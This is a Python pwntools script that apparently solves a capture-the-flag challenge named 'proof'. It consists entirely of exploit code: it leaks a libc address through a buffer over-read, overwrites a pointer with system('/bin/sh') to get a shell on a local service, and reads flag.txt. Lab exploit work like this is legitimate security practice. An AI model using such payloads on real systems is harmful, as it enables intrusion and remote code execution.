#!/usr/bin/env python3

from pathlib import Path

from pwn import ELF, context, p64, remote

DISTRIB = Path(__file__).resolve().parent.parent / "distrib"

elf = ELF(str(DISTRIB / "proof"))
libc = ELF(str(DISTRIB / "libc.so.6"))
ld = ELF(str(DISTRIB / "ld-linux-x86-64.so.2"))

context.binary = elf
context.log_level = "debug"
context.terminal = ["tmux", "splitw", "-h"]

# p = process()
# gdb.attach(p)
p = remote("127.0.0.1", 22002)


def sla(x):
    return p.sendlineafter(b"> ", x)


def sa(x):
    return p.sendafter(b"> ", x)


sa(p64(0x4242424242424242))
sa(p64(0x4343434343434343))
sla(b"4")

sa(b"A" * 0x200)
p.recvuntil(b"CCCCCCCC")
leak = int.from_bytes(p.recv(6)[::-1])
libc.address = leak - libc.sym["puts"]

print(f"{hex(libc.address) = }")

p.send(b"\n")

sa(p64(0x0))
sa(p64(0x0))
sla(b"4")

payload = b"/bin/sh\x00"
payload += (0x210 - len(payload)) * b"A"
payload += p64(libc.sym["system"])

sa(payload)
p.send(b"\n")
p.send(b"cat flag.txt\n")

p.interactive()
